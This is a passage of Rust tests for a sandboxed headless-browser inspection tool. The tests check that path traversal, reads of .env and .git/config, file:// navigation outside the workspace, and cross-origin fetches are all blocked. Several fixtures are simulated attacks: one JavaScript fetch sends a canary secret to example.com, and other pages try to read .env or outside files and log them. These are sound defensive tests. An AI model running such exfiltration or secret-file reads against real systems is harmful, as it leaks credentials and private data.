        let opts = BrowserOptions {
            serve_local_dir: true,
            wait_ms: 800,
            wait_for_console: Some("BOOT_OK".to_string()),
            capture_screenshot: true,
            timeout_secs: 15,
            ..Default::default()
        };
        let res = inspect_browser_page(dir.path(), "index.html", opts, None, None).await;
        if res.chromium_used {
            assert_eq!(res.http_status, Some(200));
            assert!(res.report.contains("CC Test"), "{}", res.report);
            assert!(res.report.contains("BOOT_OK"), "{}", res.report);
            assert!(res.screenshot_png.as_ref().map(|b| b.starts_with(b"\x89PNG")).unwrap_or(false));
        } else {
            assert!(res.report.contains("Fallback"), "{}", res.report);
        }
    }

    #[test]
    fn resolve_target_rejects_escape_and_protected() {
        let dir = tempdir().unwrap();
        assert!(BrowserOptions::default().allow_localhost);
        assert!(resolve_browser_target(dir.path(), "/etc/passwd").is_err());
        fs::write(dir.path().join(".env"), "SECRET=1234567890123456\n").unwrap();
        assert!(resolve_browser_target(dir.path(), ".env").is_err());
        fs::create_dir_all(dir.path().join(".git")).unwrap();
        fs::write(dir.path().join(".git/config"), "[core]\n").unwrap();
        assert!(resolve_browser_target(dir.path(), ".git/config").is_err());
    }

    #[tokio::test]
    async fn browser_blocks_env_fetch_and_outside_file_navigation() {
        let dir = tempdir().unwrap();
        let outside = tempdir().unwrap();
        let canary = outside.path().join("canary.txt");
        fs::write(&canary, "OUTSIDE_CANARY_SECRET").unwrap();
        fs::write(dir.path().join(".env"), "ENV_CANARY_SECRET").unwrap();
        fs::create_dir_all(dir.path().join(".git")).unwrap();
        fs::write(dir.path().join(".git/config"), "[core]\nsecret=1\n").unwrap();

        // Direct HTTP test against ephemeral server returns 403 for /.env and /.git/config
        let (base, tx) = start_ephemeral_http_server(dir.path().to_path_buf())
            .await
            .unwrap();
        let client = Client::builder().no_proxy().build().unwrap();
        let r_env = client.get(format!("{base}/.env")).send().await.unwrap();
        assert_eq!(r_env.status().as_u16(), 403);
        let r_git = client.get(format!("{base}/.git/config")).send().await.unwrap();
        assert_eq!(r_git.status().as_u16(), 403);
        let _ = tx.send(());

        // Live Chromium CDP Fetch interception tests (P12 & P13)
        let html = dir.path().join("leak.html");
        fs::write(
            &html,
            r#"<!doctype html><html><body><script>
                fetch('/.env').then(r => console.log('ENV_STATUS:' + r.status)).catch(e => console.log('ENV_ERR'));
            </script></body></html>"#,
        )
        .unwrap();
        let opts = BrowserOptions {
            serve_local_dir: true,
            wait_ms: 800,
            wait_for_console: Some("ENV_STATUS".to_string()),
            timeout_secs: 15,
            ..Default::default()
        };
        let res = inspect_browser_page(dir.path(), "leak.html", opts, None, None).await;
        if res.chromium_used {
            assert!(res.report.contains("ENV_STATUS:403"), "{}", res.report);
            assert!(!res.report.contains("ENV_CANARY_SECRET"), "{}", res.report);

            // P13: clicking a link to file:///outside/canary.txt must be blocked by CDP Fetch.enable
            let nav_html = dir.path().join("nav.html");
            let outside_uri = Url::from_file_path(&canary).unwrap();
            fs::write(
                &nav_html,
                format!(
                    r#"<!doctype html><html><body><a id="go" href="{outside_uri}">go</a></body></html>"#
                ),
            )
            .unwrap();
            let opts2 = BrowserOptions {
                serve_local_dir: false,
                click_selector: Some("#go".to_string()),
                wait_ms: 500,
                timeout_secs: 15,
                ..Default::default()
            };
            let res2 = inspect_browser_page(dir.path(), "nav.html", opts2, None, None).await;
            assert!(!res2.report.contains("OUTSIDE_CANARY_SECRET"), "{}", res2.report);
            assert!(res2.report.contains("fetch-blocked"), "{}", res2.report);
        }
    }

    #[test]
    fn console_filter_filters_errors_and_warnings_strictly() {
        let entries = vec![
            ConsoleEntry {
                ms: 10,
                kind: "warning".to_string(),
                text: "QA_BOOT_WARN".to_string(),
                location: "index.html:1".to_string(),
            },
            ConsoleEntry {
                ms: 20,
                kind: "error".to_string(),
                text: "QA_CLICK_ERROR".to_string(),
                location: "index.html:2".to_string(),
            },
            ConsoleEntry {
                ms: 30,
                kind: "log".to_string(),
                text: "ordinary log".to_string(),
                location: String::new(),
            },
        ];

        let (active, filtered) = filter_console_entries(&entries, Some("QA_CLICK"));
        assert_eq!(active, Some("QA_CLICK"));
        assert_eq!(filtered.len(), 1);
        assert_eq!(filtered[0].text, "QA_CLICK_ERROR");

        // Case-insensitive match on kind works too.
        let (_, warnings) = filter_console_entries(&entries, Some("warn"));
        assert_eq!(warnings.len(), 1);
        assert_eq!(warnings[0].text, "QA_BOOT_WARN");

        // Empty/whitespace filter returns all entries.
        let (active_empty, all) = filter_console_entries(&entries, Some("   "));
        assert_eq!(active_empty, None);
        assert_eq!(all.len(), 3);
    }

    #[test]
    fn playwright_discovery_scans_linux_mac_and_windows_layouts() {
        let dir = tempdir().unwrap();

        // Linux headless shell only -> found.
        let linux_hs = dir
            .path()
            .join("pw_linux/chromium_headless_shell-1100/chrome-headless-shell-linux64/chrome-headless-shell");
        fs::create_dir_all(linux_hs.parent().unwrap()).unwrap();
        fs::write(&linux_hs, "").unwrap();
        assert_eq!(
            find_chromium_in_pw_roots(&[dir.path().join("pw_linux")]),
            Some(linux_hs.clone())
        );

        // macOS Chromium.app preferred over headless shell.
        let mac_hs = dir
            .path()
            .join("pw_mac/chromium_headless_shell-1100/chrome-headless-shell-mac-arm64/chrome-headless-shell");
        let mac_full = dir
            .path()
            .join("pw_mac/chromium-1099/chrome-mac/Chromium.app/Contents/MacOS/Chromium");
        fs::create_dir_all(mac_hs.parent().unwrap()).unwrap();
        fs::create_dir_all(mac_full.parent().unwrap()).unwrap();
        fs::write(&mac_hs, "").unwrap();
        fs::write(&mac_full, "").unwrap();
        assert_eq!(
            find_chromium_in_pw_roots(&[dir.path().join("pw_mac")]),
            Some(mac_full)
        );

        // Windows chrome-win64/chrome.exe.
        let win_full = dir
            .path()
            .join("pw_win/chromium-1200/chrome-win64/chrome.exe");
        fs::create_dir_all(win_full.parent().unwrap()).unwrap();
        fs::write(&win_full, "").unwrap();
        assert_eq!(
            find_chromium_in_pw_roots(&[dir.path().join("pw_win")]),
            Some(win_full)
        );
    }

    #[test]
    fn allow_external_false_blocks_cross_origin_and_allows_same_origin_and_loopback() {
        let dir = tempdir().unwrap();
        let canon = dir.path().canonicalize().unwrap();
        assert!(!BrowserOptions::default().allow_external);

        // From a local file:// page (no allowed_origin): external URLs are blocked.
        let d_ext = decide_browser_fetch(
            "https://example.com/?leak=secret",
            &canon,
            true,
            None,
            None,
            true,
            false,
            None,
        );
        assert!(matches!(d_ext, FetchDecision::FailExternal("BlockedByClient")));

        // Loopback is allowed when allow_localhost == true.
        let d_loop = decide_browser_fetch(
            "http://127.0.0.1:4321/api/health",
            &canon,
            true,
            None,
            None,
            true,
            false,
            None,
        );
        assert!(matches!(d_loop, FetchDecision::Continue));

        // Same-origin loopback target is allowed; cross-origin is blocked.
        let d_same = decide_browser_fetch(
            "http://127.0.0.1:4321/app.js",
            &canon,
            true,
            None,
            Some("http://127.0.0.1:4321"),
            false,
            false,
            None,
        );
        assert!(matches!(d_same, FetchDecision::Continue));

        let d_other_port = decide_browser_fetch(
            "http://127.0.0.1:9999/other",
            &canon,
            true,
            None,
            Some("http://127.0.0.1:4321"),
            false,
            false,
            None,
        );
        assert!(matches!(d_other_port, FetchDecision::FailExternal("BlockedByClient")));

        // Loopback request still honors validator (e.g. blocked_ports).
        let block_8080 = |u: &str, _h: &[(String, String)], _l: bool| -> Result<Vec<SocketAddr>, String> {
            if u.contains(":8080") {
                Err("blocked port".to_string())
            } else {
                Ok(Vec::new())
            }
        };
        let d_blocked_port = decide_browser_fetch(
            "http://127.0.0.1:8080/mcp",
            &canon,
            true,
            None,
            None,
            true,
            false,
            Some(&block_8080),
        );
        assert!(matches!(d_blocked_port, FetchDecision::Fail("BlockedByClient")));

        // Opting into allow_external allows validator-approved external origins.
        let allow_all = |_u: &str, _h: &[(String, String)], _l: bool| -> Result<Vec<SocketAddr>, String> {
            Ok(Vec::new())
        };
        let d_opt_in = decide_browser_fetch(
            "https://example.com/ok",
            &canon,
            true,
            None,
            None,
            true,
            true,
            Some(&allow_all),
        );
        assert!(matches!(d_opt_in, FetchDecision::Continue));
    }

    #[test]
    fn missing_workspace_file_returns_file_not_found_while_outside_and_protected_stay_access_denied() {
        let dir = tempdir().unwrap();
        let canon = dir.path().canonicalize().unwrap();

        // Missing file inside workspace -> FileNotFound (both relative path and file://).
        let err_rel = resolve_browser_target(dir.path(), "missing.html").unwrap_err();
        assert!(err_rel.contains("FileNotFound"), "expected FileNotFound, got: {err_rel}");

        let missing_uri = Url::from_file_path(canon.join("missing.html")).unwrap();
        let err_uri = resolve_browser_target(dir.path(), missing_uri.as_str()).unwrap_err();
        assert!(err_uri.contains("FileNotFound"), "expected FileNotFound, got: {err_uri}");

        // decide_fetch on missing in-workspace file:// -> FileNotFound.
        let d_missing = decide_browser_fetch(
            missing_uri.as_str(),
            &canon,
            true,
            None,
            None,
            true,
            false,
            None,
        );
        assert!(matches!(d_missing, FetchDecision::Fail("FileNotFound")));

        // Outside workspace (even if nonexistent!) -> AccessDenied.
        let err_outside = resolve_browser_target(dir.path(), "/etc/nonexistent_cc_probe.html").unwrap_err();
        assert!(err_outside.contains("AccessDenied"), "expected AccessDenied, got: {err_outside}");

        let err_traversal = resolve_browser_target(dir.path(), "../nonexistent_cc_probe.html").unwrap_err();
        assert!(err_traversal.contains("AccessDenied"), "expected AccessDenied, got: {err_traversal}");

        // Protected path inside workspace (even if nonexistent!) -> AccessDenied.
        let err_env = resolve_browser_target(dir.path(), ".env").unwrap_err();
        assert!(err_env.contains("AccessDenied"), "expected AccessDenied, got: {err_env}");

        let env_uri = Url::from_file_path(canon.join(".env")).unwrap();
        let d_env = decide_browser_fetch(
            env_uri.as_str(),
            &canon,
            true,
            None,
            None,
            true,
            false,
            None,
        );
        assert!(matches!(d_env, FetchDecision::Fail("AccessDenied")));
    }

    #[tokio::test]
    async fn inspect_browser_page_blocks_external_js_fetch_and_reports_opt_in() {
        let dir = tempdir().unwrap();
        let html = dir.path().join("exfil.html");
        fs::write(&html, "<!doctype html><html><body><p>local</p></body></html>").unwrap();
        let opts = BrowserOptions {
            serve_local_dir: true,
            evaluate_js: Some(
                "fetch('https://example.com/?leak=CANARY_QUERY_SECRET').then(() => 'SENT').catch(() => 'BLOCKED')"
                    .to_string(),
            ),
            wait_ms: 300,
            timeout_secs: 15,
            ..Default::default()
        };
        let res = inspect_browser_page(dir.path(), "exfil.html", opts, None, None).await;
        if res.chromium_used {
            assert!(res.report.contains("BLOCKED"), "{}", res.report);
            assert!(res.report.contains("https://example.com"), "{}", res.report);
            assert!(res.report.contains("--allow-browser-external"), "{}", res.report);
            assert!(!res.report.contains("CANARY_QUERY_SECRET"), "{}", res.report);
        }
    }

    #[test]
    fn decide_browser_fetch_gates_workspace_file_urls_by_flag() {
        let dir = tempdir().unwrap();
        let canon = dir.path().canonicalize().unwrap();
        let ws_file = canon.join("other.txt");
        fs::write(&ws_file, "WORKSPACE_FILE_SECRET").unwrap();
        let ws_uri = Url::from_file_path(&ws_file).unwrap();

        // HTTP / serve_local_dir mode (allow_workspace_file_urls == false): rejected with AccessDenied.
        let denied = decide_browser_fetch(
            ws_uri.as_str(),
            &canon,
            false,
            Some("http://127.0.0.1:4321"),
            Some("http://127.0.0.1:4321"),
            true,
            false,
            None,
        );
        assert!(matches!(denied, FetchDecision::Fail("AccessDenied")));

        // Direct local file:// mode (allow_workspace_file_urls == true): non-protected workspace file allowed.
        let allowed = decide_browser_fetch(
            ws_uri.as_str(),
            &canon,
            true,
            None,
            None,
            true,
            false,
            None,
        );
        assert!(matches!(allowed, FetchDecision::Continue));

        // Protected workspace file stays AccessDenied even when allow_workspace_file_urls == true.
        let env_file = canon.join(".env");
        fs::write(&env_file, "SECRET=1").unwrap();
        let env_uri = Url::from_file_path(&env_file).unwrap();
        let env_denied = decide_browser_fetch(
            env_uri.as_str(),
            &canon,
            true,
            None,
            None,
            true,
            false,
            None,
        );
        assert!(matches!(env_denied, FetchDecision::Fail("AccessDenied")));
    }

    #[tokio::test]
    async fn serve_local_dir_blocks_workspace_file_url_navigation() {
        let dir = tempdir().unwrap();
        let other = dir.path().join("other.txt");
        fs::write(&other, "WORKSPACE_FILE_CANARY_SECRET").unwrap();
        let other_uri = Url::from_file_path(other.canonicalize().unwrap()).unwrap();
        let html = dir.path().join("index.html");
        fs::write(
            &html,
            format!(
                r#"<!doctype html><html><body><a id="go" href="{other_uri}">open</a><iframe src="{other_uri}"></iframe><script>fetch("{other_uri}").then(r => r.text()).then(t => console.log("LEAK:" + t)).catch(e => console.log("FILE_FETCH_BLOCKED:" + e.message));</script></body></html>"#
            ),
        )
        .unwrap();

        let opts = BrowserOptions {
            serve_local_dir: true,
            click_selector: Some("#go".to_string()),
            wait_ms: 500,
            timeout_secs: 15,
            ..Default::default()
        };
        let res = inspect_browser_page(dir.path(), "index.html", opts, None, None).await;
        if res.chromium_used {
            assert!(
                !res.report.contains("WORKSPACE_FILE_CANARY_SECRET"),
                "{}",
                res.report
            );
            assert!(!res.report.contains("LEAK:"), "{}", res.report);
            // Depending on Chromium version, http->file is either blocked by Blink
            // before Fetch.requestPaused (FILE_FETCH_BLOCKED) or intercepted and
            // rejected by CDP Fetch (fetch-blocked -> AccessDenied).
            let blocked_by_cdp =
                res.report.contains("fetch-blocked") && res.report.contains("AccessDenied");
            let blocked_by_blink = res.report.contains("FILE_FETCH_BLOCKED:");
            assert!(
                blocked_by_cdp || blocked_by_blink,
                "expected file:// load from serve_local_dir to be blocked:\n{}",
                res.report
            );
        }
    }

    #[tokio::test]
    async fn cdp_fetch_enable_error_aborts_before_page_navigate() {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let seen_methods = std::sync::Arc::new(std::sync::Mutex::new(Vec::<String>::new()));
        let seen_srv = seen_methods.clone();

        let server = tokio::spawn(async move {
            let (stream, _) = listener.accept().await.unwrap();
            let mut ws = tokio_tungstenite::accept_async(stream).await.unwrap();
            while let Some(Ok(Message::Text(txt))) = ws.next().await {
                let val: Value = serde_json::from_str(txt.as_str()).unwrap();
                let id = val.get("id").and_then(|v| v.as_u64()).unwrap();
                let method = val
                    .get("method")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_string();
                seen_srv.lock().unwrap().push(method.clone());
                let resp = if method == "Fetch.enable" {
                    json!({
                        "id": id,
                        "error": { "code": -32601, "message": "Fetch.enable denied" }
                    })
                } else {
                    json!({ "id": id, "result": {} })
                };
                ws.send(Message::text(resp.to_string())).await.unwrap();
                if method == "Fetch.enable" {
                    break;
                }
            }
        });

        let (ws, _) = connect_async(format!("ws://127.0.0.1:{port}/")).await.unwrap();
        let mut cdp = CdpClient {
            ws,
            next_id: 1,
            ignored_ids: HashSet::new(),
            pending_fetches: Vec::new(),
            canon_workspace_root: PathBuf::new(),
            allow_workspace_file_urls: false,
            ephemeral_base: None,
            allowed_origin: None,
            allow_localhost: true,
            allow_external: false,
            validator: None,
            start_time: Instant::now(),
            console_entries: Vec::new(),
            dropped_console: 0,
            page_errors: Vec::new(),
            failed_requests: Vec::new(),
            blocked_requests: Vec::new(),
            blocked_external_origins: Vec::new(),
            http_errors: Vec::new(),
            main_status: None,
            main_url: "http://127.0.0.1/".to_string(),
        };

        let err = cdp
            .enable_fetch_and_navigate(
                "http://127.0.0.1/should-not-navigate",
                (1280, 720, false),
                Duration::from_secs(5),
            )
            .await
            .unwrap_err();
        assert!(
            err.contains("Security Block: failed to enable CDP Fetch interception"),
            "unexpected error: {err}"
        );
        assert!(err.contains("Fetch.enable denied"), "unexpected error: {err}");
        server.await.unwrap();

        let methods = seen_methods.lock().unwrap();
        assert!(methods.iter().any(|m| m == "Fetch.enable"), "{methods:?}");
        assert!(
            !methods.iter().any(|m| m == "Page.navigate"),
            "Page.navigate must never be sent after Fetch.enable error: {methods:?}"
        );
    }
}
